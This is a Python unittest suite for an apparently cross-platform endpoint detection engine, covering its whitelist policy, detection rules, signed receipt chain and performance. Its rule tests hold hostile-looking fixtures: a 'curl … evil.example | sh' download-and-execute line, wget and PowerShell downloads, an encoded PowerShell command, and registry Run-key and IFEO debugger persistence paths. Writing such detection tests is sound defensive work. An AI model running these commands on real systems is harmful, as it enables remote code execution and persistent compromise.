# -*- coding: utf-8 -*-
"""core/ 跨平台内核的单元测试（标准库 unittest）。

对应 docs/platforms/parity.md 中的「PowerShell 测试 → Python 测试」对照表。
运行：python -m unittest discover -s tests -p "test_*.py"
"""
import io
import json
import os
import shutil
import sys
import tempfile
import time
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)

from core import models, policy, receipts, rules, store


# ---------------------------------------------------------------- models
class TestModels(unittest.TestCase):
    def test_event_roundtrip(self):
        ev = models.Event(
            event_type=models.EVENT_PROCESS_CREATE, host='h1', os='linux',
            process=models.Process(name='bash', path='/bin/bash', pid=1, ppid=0,
                                   command_line='bash -c id'),
            parent=models.Process(name='sshd', path='/usr/sbin/sshd'),
            target={'path': '/tmp/a'},
        )
        again = models.Event.from_dict(ev.to_dict())
        self.assertEqual(again.process.name, 'bash')
        self.assertEqual(again.parent_image, '/usr/sbin/sshd')
        self.assertEqual(again.target['path'], '/tmp/a')

    def test_event_from_json(self):
        line = json.dumps({'event_type': 'process_create', 'process': {'name': 'x'}})
        ev = models.Event.from_json(line)
        self.assertEqual(ev.event_type, 'process_create')
        self.assertEqual(ev.image, 'x')

    def test_alert_json_has_schema_and_compact(self):
        a = models.Alert(rule='R2', rule_name='编码命令行', level='high')
        s = a.to_json()
        self.assertIn('"schema":"aegis-alert/v1"', s)
        self.assertNotIn(' ', s)

    def test_alert_roundtrip_ignores_unknown_fields(self):
        a = models.Alert(rule='R1', rule_name='x')
        d = a.to_dict()
        d['future_field'] = 'ignored'
        b = models.Alert.from_dict(d)
        self.assertEqual(b.rule, 'R1')

    def test_tolerance_counts_entries(self):
        data = {
            'version': 1,
            'categories': {
                'a': {'processNames': ['x', 'y'], 'hardPaths': ['C:/p'], 'pathPrefixes': [], 'cmdlinePatterns': []},
                'b': {'processNames': [], 'hardPaths': [], 'pathPrefixes': ['D:/w/'], 'cmdlinePatterns': ['*ops*']},
            },
            'forbiddenTargets': ['lsass'],
        }
        tol = models.Tolerance(data)
        self.assertEqual(tol.count, 6)  # 2 names + 1 hard + 1 prefix + 1 cmdline + 1 forbidden
        self.assertEqual(tol.process_names, ['x', 'y'])


# ---------------------------------------------------------------- policy
class TestPolicy(unittest.TestCase):
    def setUp(self):
        self.tol = models.Tolerance({
            'version': 2,
            'categories': {
                'base': {
                    'processNames': ['explorer', 'Code'],
                    'hardPaths': ['C:\\Windows\\explorer.exe'],
                    'pathPrefixes': ['D:\\Work\\'],
                    'cmdlinePatterns': ['*C:\\Ops\\*'],
                }
            },
            'forbiddenTargets': ['lsass'],
        })

    def test_load_missing_file_returns_empty(self):
        tol = policy.load_tolerance(os.path.join(tempfile.gettempdir(), '__no_such_tol__.json'))
        self.assertEqual(tol.count, 0)
        self.assertEqual(tol.source, 'default(empty)')

    def test_load_real_tolerance_has_many_rules(self):
        # 仓库里的真实清单（如存在）
        path = os.path.join(ROOT, 'computer', 'immune-tolerance.json')
        if not os.path.isfile(path):
            self.skipTest('真实清单不存在')
        tol = policy.load_tolerance(path)
        self.assertGreaterEqual(tol.count, 80)

    def test_process_name_case_insensitive(self):
        self.assertTrue(policy.is_tolerated(self.tol, process_name='EXPLORER'))
        self.assertFalse(policy.is_tolerated(self.tol, process_name='not-whitelisted'))

    def test_hard_path_exact_match_only(self):
        self.assertTrue(policy.is_tolerated(self.tol, path='c:\\windows\\EXPLORER.EXE'))
        self.assertFalse(policy.is_tolerated(self.tol, path='C:\\Windows\\explorer2.exe'))

    def test_path_prefix_boundary(self):
        self.assertTrue(policy.is_tolerated(self.tol, path='D:\\Work\\a\\b.exe'))
        self.assertFalse(policy.is_tolerated(self.tol, path='D:\\Workshop\\b.exe'))

    def test_cmdline_glob(self):
        self.assertTrue(policy.is_tolerated(self.tol, command_line='powershell -File C:\\Ops\\x.ps1'))
        self.assertFalse(policy.is_tolerated(self.tol, command_line='powershell -File C:\\Evil\\x.ps1'))

    def test_forbidden_by_name(self):
        self.assertTrue(policy.is_forbidden(self.tol, process_name='LSASS'))
        self.assertFalse(policy.is_forbidden(self.tol, process_name='notepad'))

    def test_forbidden_system_critical_paths(self):
        for stem in ('lsass', 'csrss', 'winlogon', 'wininit', 'services'):
            self.assertTrue(policy.is_forbidden(self.tol, path='C:\\Windows\\System32\\%s.exe' % stem),
                            stem)
        self.assertFalse(policy.is_forbidden(self.tol, path='C:\\Windows\\System32\\notepad.exe'))

    def test_forbidden_is_independent_of_tolerance(self):
        # 禁区判定独立于白名单：lsass 不在白名单，但仍属禁区；调用方必须先查禁区再谈白名单
        self.assertFalse(policy.is_tolerated(self.tol, process_name='lsass'))
        self.assertTrue(policy.is_forbidden(self.tol, process_name='lsass'))


# ---------------------------------------------------------------- rules
def _proc_ev(image, cmd='', parent='', etype=models.EVENT_PROCESS_CREATE, **kw):
    return models.Event(
        event_type=etype, host='h', os='linux',
        process=models.Process(name=os.path.basename(image), path=image, command_line=cmd),
        parent=models.Process(name=os.path.basename(parent), path=parent),
        target=kw.get('target', {}),
    )


class TestRules(unittest.TestCase):
    def rules_hit(self, ev):
        return [a.rule for a in rules.evaluate(ev)]

    def test_r1_office_spawns_shell(self):
        ev = _proc_ev('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
                      parent='C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE')
        self.assertIn('R1', self.rules_hit(ev))

    def test_r1_not_triggered_for_normal_parent(self):
        ev = _proc_ev('C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', parent='C:\\Windows\\explorer.exe')
        self.assertNotIn('R1', self.rules_hit(ev))

    def test_r2_encoded_command(self):
        ev = _proc_ev('/usr/bin/pwsh', cmd='pwsh -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==')
        # base64 长度不足 20 的样例也应触发 frombase64 变体
        ev2 = _proc_ev('/usr/bin/pwsh', cmd='powershell -EncodedCommand ' + 'A' * 40)
        self.assertIn('R2', self.rules_hit(ev2))

    def test_r2_not_triggered_for_plain_command(self):
        ev = _proc_ev('/bin/ls', cmd='ls -la /tmp')
        self.assertNotIn('R2', self.rules_hit(ev))

    def test_r3_download_exec(self):
        ev = _proc_ev('/bin/bash', cmd='curl -s http://evil.example/x.sh | sh')
        self.assertIn('R3', self.rules_hit(ev))

    def test_r3_not_triggered_without_url(self):
        ev = _proc_ev('/bin/bash', cmd='curl --version')
        self.assertNotIn('R3', self.rules_hit(ev))

    def test_r16_registry_run_key(self):
        ev = models.Event(event_type=models.EVENT_REGISTRY_WRITE,
                          process=models.Process(name='reg', path='C:\\Windows\\reg.exe'),
                          target={'path': 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\evil'})
        self.assertIn('R16', self.rules_hit(ev))

    def test_r16_winlogon_shell(self):
        ev = models.Event(event_type=models.EVENT_REGISTRY_WRITE,
                          target={'key': 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell'})
        self.assertIn('R16', self.rules_hit(ev))

    def test_r16_plain_registry_write_no_alert(self):
        ev = models.Event(event_type=models.EVENT_REGISTRY_WRITE,
                          target={'path': 'HKLM\\SOFTWARE\\Vendor\\Config\\Value'})
        self.assertNotIn('R16', self.rules_hit(ev))

    def test_r6_suspicious_port(self):
        ev = models.Event(event_type=models.EVENT_NETWORK_CONNECT,
                          process=models.Process(name='nc', path='/usr/bin/nc'),
                          target={'host': '1.2.3.4', 'port': 4444})
        self.assertIn('R6', self.rules_hit(ev))

    def test_r6_common_port_no_alert(self):
        ev = models.Event(event_type=models.EVENT_NETWORK_CONNECT,
                          target={'host': '1.2.3.4', 'port': 443})
        self.assertNotIn('R6', self.rules_hit(ev))

    def test_alert_fields_populated(self):
        ev = _proc_ev('/bin/bash', cmd='wget http://x/y -O /tmp/y', parent='/usr/sbin/sshd')
        alerts = rules.evaluate(ev)
        self.assertTrue(alerts)
        a = alerts[0]
        self.assertEqual(a.os, 'linux')
        self.assertTrue(a.rule.startswith('R'))
        self.assertTrue(a.technique)

    def test_evaluate_all_aggregates(self):
        evs = [
            _proc_ev('/bin/bash', cmd='curl http://x/y | sh'),
            models.Event(event_type=models.EVENT_NETWORK_CONNECT, target={'port': 4444}),
        ]
        self.assertEqual(len(rules.evaluate_all(evs)), 2)



    def test_r3_curl_with_flags_before_url(self):
        """双跑对比发现：原 R3 只匹配 "curl http"，会漏 "curl -s --max-time 1 http://…"。"""
        ev = _proc_ev('/bin/bash', cmd='curl -s --connect-timeout 1 http://127.0.0.1/x.sh')
        self.assertIn('R3', [a.rule for a in rules.evaluate(ev)])

    def test_r3_wget_and_powershell_download(self):
        for cmd in ('wget http://x/y.sh',
                    'wget -q -O- http://x/y.sh',
                    'Invoke-WebRequest http://x/y -OutFile y'):
            ev = _proc_ev('/bin/bash', cmd=cmd)
            self.assertIn('R3', [a.rule for a in rules.evaluate(ev)], cmd)

    def test_r2_windowstyle_hidden(self):
        ev = _proc_ev('/usr/bin/pwsh', cmd='pwsh -WindowStyle Hidden -File x.ps1')
        self.assertIn('R2', [a.rule for a in rules.evaluate(ev)])

    def test_r16_ifeo_debugger(self):
        ev = models.Event(event_type=models.EVENT_REGISTRY_WRITE,
                          target={'path': 'HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\\Debugger'})
        self.assertIn('R16', [a.rule for a in rules.evaluate(ev)])

    def test_r16_hku_user_run(self):
        ev = models.Event(event_type=models.EVENT_REGISTRY_WRITE,
                          target={'path': 'HKU\\S-1-5-21-1\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\X'})
        self.assertIn('R16', [a.rule for a in rules.evaluate(ev)])

# ---------------------------------------------------------------- receipts
class TestReceipts(unittest.TestCase):
    def test_canonical_sorted(self):
        self.assertEqual(receipts.canonical_json({'b': 1, 'a': 2}), '{"a":2,"b":1}')

    def test_canonical_nested(self):
        self.assertEqual(receipts.canonical_json({'z': {'b': 1, 'a': 2}}), '{"z":{"a":2,"b":1}}')

    def test_canonical_list_and_unicode(self):
        out = receipts.canonical_json({'x': ['中', 1, True, None]})
        self.assertIn('"中"', out)

    def test_hash_stable_and_format(self):
        r = {'receipt_id': 'cap-1', 'decision': 'Confirm'}
        h1, h2 = receipts.receipt_hash(r), receipts.receipt_hash(r)
        self.assertEqual(h1, h2)
        self.assertRegex(h1, r'^sha256:[a-f0-9]{64}$')

    def test_hash_sensitive(self):
        a = receipts.receipt_hash({'receipt_id': 'cap-1', 'decision': 'Confirm'})
        b = receipts.receipt_hash({'receipt_id': 'cap-1', 'decision': 'Deny'})
        self.assertNotEqual(a, b)

    def test_zero_chain_head(self):
        self.assertEqual(receipts.last_hash([]), receipts.ZERO_HASH)

    def test_append_and_verify_chain(self):
        lines = []
        for i in range(3):
            lines.append(receipts.append_receipt(lines, {'receipt_id': 'cap-%d' % i, 'decision': 'Allow'}))
        res = receipts.verify_chain(lines)
        self.assertTrue(res['ok'], res)
        self.assertEqual(res['total'], 3)

    def test_append_signs_and_requires_signed(self):
        lines = [receipts.append_receipt([], {'receipt_id': 'cap-1', 'decision': 'Allow'})]
        obj = json.loads(lines[0])
        self.assertIn('sig', obj)
        res = receipts.verify_chain(lines, require_signed=True)
        self.assertTrue(res['ok'], res)
        self.assertEqual(res['signed'], 1)

    def test_rewritten_chain_without_key_rejected(self):
        # 攻击者拿到旧链，改写内容并重算 hash，但无法在没有密钥时伪造 sig
        lines = [receipts.append_receipt([], {'receipt_id': 'cap-1', 'decision': 'Deny'})]
        obj = json.loads(lines[0])
        obj['decision'] = 'Allow'
        obj.pop('sig', None)
        obj['hash'] = receipts.receipt_hash(obj)
        res = receipts.verify_chain([json.dumps(obj, ensure_ascii=False)], require_signed=True)
        self.assertFalse(res['ok'])
        self.assertEqual(res['failures'][0]['reason'], 'missing signature')

    def test_tamper_detected(self):
        lines = [receipts.append_receipt([], {'receipt_id': 'cap-1', 'decision': 'Deny'})]
        obj = json.loads(lines[0])
        obj['decision'] = 'Allow'
        res = receipts.verify_chain([json.dumps(obj, ensure_ascii=False)])
        self.assertFalse(res['ok'])

    def test_broken_chain_detected(self):
        l1 = receipts.append_receipt([], {'receipt_id': 'a'})
        l2 = receipts.append_receipt([l1], {'receipt_id': 'b'})
        # 去掉第一条，链断裂
        res = receipts.verify_chain([l2])
        self.assertFalse(res['ok'])

    def test_bad_json_counted_as_failure(self):
        res = receipts.verify_chain(['not json'])
        self.assertFalse(res['ok'])
        self.assertEqual(res['total'], 1)


# ---------------------------------------------------------------- store
class TestStore(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='aegis-core-store-')

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_read_events_skips_bad_lines(self):
        p = os.path.join(self.tmp, 'ev.jsonl')
        with open(p, 'w', encoding='utf-8') as f:
            f.write(json.dumps({'event_type': 'process_create'}) + '\n')
            f.write('BROKEN\n')
            f.write(json.dumps({'event_type': 'network_connect'}) + '\n')
        evs = list(store.read_events(p))
        self.assertEqual(len(evs), 2)

    def test_read_events_missing_file(self):
        self.assertEqual(list(store.read_events(os.path.join(self.tmp, 'nope.jsonl'))), [])

    def test_write_and_read_alerts_newest_first(self):
        p = os.path.join(self.tmp, 'alerts.jsonl')
        n = store.write_alerts(p, [models.Alert(rule='R%d' % i, rule_name='x') for i in range(3)])
        self.assertEqual(n, 3)
        alerts = store.read_alerts(p, limit=10)
        self.assertEqual([a.rule for a in alerts], ['R2', 'R1', 'R0'])

    def test_read_alerts_limit(self):
        p = os.path.join(self.tmp, 'alerts2.jsonl')
        store.write_alerts(p, [models.Alert(rule='R%d' % i, rule_name='x') for i in range(10)])
        self.assertEqual(len(store.read_alerts(p, limit=3)), 3)


if __name__ == '__main__':
    unittest.main(verbosity=2)


# ---------------------------------------------------------------- fail-closed 回归
class TestPolicyFailClosed(unittest.TestCase):
    """第三方反馈 2026-11-07 的回归：白名单缺失/损坏时，系统关键进程必须仍是禁区。

    旧实现把"缺失"与"损坏"都当成空白名单，导致 is_forbidden('lsass') 返回 False（fail-open）。
    """

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix='aegis-failclosed-')

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _write_bad(self):
        p = os.path.join(self.tmp, 'bad.json')
        with io.open(p, 'w', encoding='utf-8') as f:
            f.write('{not json')
        return p

    def test_missing_tolerance_is_marked_missing(self):
        tol = policy.load_tolerance(os.path.join(self.tmp, 'nope.json'))
        self.assertEqual(tol.status, 'missing')
        self.assertTrue(tol.degraded)

    def test_corrupt_tolerance_is_marked_error(self):
        tol = policy.load_tolerance(self._write_bad())
        self.assertEqual(tol.status, 'error')
        self.assertTrue(tol.degraded)
        self.assertTrue(tol.error)

    def test_forbidden_system_critical_even_without_tolerance(self):
        for status_path in (os.path.join(self.tmp, 'nope.json'), self._write_bad()):
            tol = policy.load_tolerance(status_path)
            for name in ('lsass', 'csrss', 'winlogon', 'wininit', 'services', 'LSASS.EXE'):
                self.assertTrue(policy.is_forbidden(tol, process_name=name),
                                '缺失/损坏白名单时 %s 仍必须是禁区' % name)

    def test_forbidden_by_path_without_tolerance(self):
        tol = policy.load_tolerance(os.path.join(self.tmp, 'nope.json'))
        self.assertTrue(policy.is_forbidden(tol, path='C:\\Windows\\System32\\lsass.exe'))
        self.assertFalse(policy.is_forbidden(tol, path='C:\\Windows\\System32\\notepad.exe'))

    def test_no_over_trust_when_degraded(self):
        tol = policy.load_tolerance(os.path.join(self.tmp, 'nope.json'))
        self.assertFalse(policy.is_tolerated(tol, process_name='explorer'))

    def test_require_healthy_raises_when_degraded(self):
        for p in (os.path.join(self.tmp, 'nope.json'), self._write_bad()):
            tol = policy.load_tolerance(p)
            with self.assertRaises(policy.PolicyDegradedError):
                policy.require_healthy(tol)

    def test_require_healthy_passes_for_real_tolerance(self):
        real = os.path.join(ROOT, 'computer', 'immune-tolerance.json')
        if not os.path.isfile(real):
            self.skipTest('真实白名单不存在')
        tol = policy.load_tolerance(real)
        self.assertEqual(tol.status, 'ok')
        self.assertFalse(tol.degraded)
        policy.require_healthy(tol)  # 不抛异常即通过


# ---------------------------------------------------------------- 性能（P1 硬化）
class TestReceiptsPerformance(unittest.TestCase):
    """AI-CAP 回执链的性能与篡改定位（P1 硬化）。

    优化前：3000 条逐条追加 14.4s（last_hash 每次全量扫描 → O(n²)）；
    优化后：< 1s。这里用宽松阈值（3s）防 CI 抖动，同时锁住"不会退回 O(n²)"。
    """

    def test_chain_5000_append_fast(self):
        lines = []
        t0 = time.time()
        for i in range(5000):
            lines.append(receipts.append_receipt(
                lines, {'seq': i, 'ts': '2026-11-07T00:00:00Z', 'action': 'test'}))
        elapsed = time.time() - t0
        self.assertEqual(len(lines), 5000)
        self.assertLess(elapsed, 3.0, '5000 条追加耗时 %.2fs，疑似退回 O(n²)' % elapsed)
        res = receipts.verify_chain(lines)
        self.assertTrue(res['ok'])
        self.assertEqual(res['total'], 5000)

    def test_verify_chain_detects_tamper_and_locates_index(self):
        lines = [receipts.append_receipt(
            [], {'seq': i, 'action': 'test'}) for i in range(20)]
        lines[10] = lines[10].replace('"test"', '"tampered"')
        res = receipts.verify_chain(lines)
        self.assertFalse(res['ok'])
        reasons = [f['reason'] for f in res['failures']]
        self.assertIn('hash mismatch', reasons)
        self.assertIn('broken chain', reasons)
        idxs = [f['index'] for f in res['failures']]
        self.assertIn(11, idxs)  # 1-based 行号 = 第 11 行

    def test_empty_chain_and_last_hash(self):
        self.assertEqual(receipts.last_hash([]), receipts.ZERO_HASH)
        self.assertEqual(receipts.last_hash(['', '   ']), receipts.ZERO_HASH)

    def test_last_hash_skips_garbage_and_blank(self):
        good = receipts.append_receipt([], {'seq': 1, 'action': 'x'})
        lines = ['not json', '', good, '   ', '{bad json']
        h = json.loads(good)['hash']
        self.assertEqual(receipts.last_hash(lines), h)

    def test_genesis_prev_hash(self):
        first = receipts.append_receipt([], {'seq': 0})
        self.assertEqual(json.loads(first)['prev_hash'], receipts.ZERO_HASH)


class TestPolicyPerformance(unittest.TestCase):
    """大名单加载/查询性能（P1 硬化）。

    优化前：10k 名单 × 10k 次查询 = 25.4s（每次查询重建集合）；
    优化后：< 0.1s（Tolerance 加载时预计算 frozenset）。
    """

    def _tol(self, n=10000):
        names = ['proc%05d' % i for i in range(n)]
        return policy.Tolerance({'version': 2, 'categories': {'c': {
            'processNames': names, 'hardPaths': ['C:\\Windows\\System32\\x.exe'],
            'pathPrefixes': ['C:\\Program Files\\Tool\\'],
            'cmdlinePatterns': []}}})

    def test_large_tolerance_query_fast(self):
        tol = self._tol()
        self.assertEqual(len(tol.process_names), 10000)
        t0 = time.time()
        hits = sum(1 for i in range(10000) if policy.is_tolerated(tol, process_name='proc%05d' % i))
        elapsed = time.time() - t0
        self.assertEqual(hits, 10000)
        self.assertLess(elapsed, 2.0, '大名单查询耗时 %.2fs，疑似每次重建集合' % elapsed)

    def test_precomputed_sets_match_raw_lists(self):
        tol = self._tol(100)
        self.assertEqual(len(tol._process_norm), len(set(x.lower() for x in tol.process_names)))
        self.assertEqual(len(tol._path_prefixes_lower), len(tol.path_prefixes))
        self.assertEqual(len(tol._hard_paths_lower), len(tol.hard_paths))

    def test_precomputed_semantics_case_insensitive(self):
        tol = self._tol(3)
        self.assertTrue(policy.is_tolerated(tol, process_name='PROC00000'))
        self.assertTrue(policy.is_tolerated(tol, path='C:\\Program Files\\Tool\\bin\\a.exe'))
        self.assertTrue(policy.is_tolerated(tol, path='C:\\WINDOWS\\SYSTEM32\\X.EXE'))

    def test_forbidden_still_true_with_large_list(self):
        tol = self._tol(1000)
        self.assertTrue(policy.is_forbidden(tol, process_name='lsass'))
        self.assertTrue(policy.is_forbidden(tol, process_name='definitely-not-forbidden') is False)
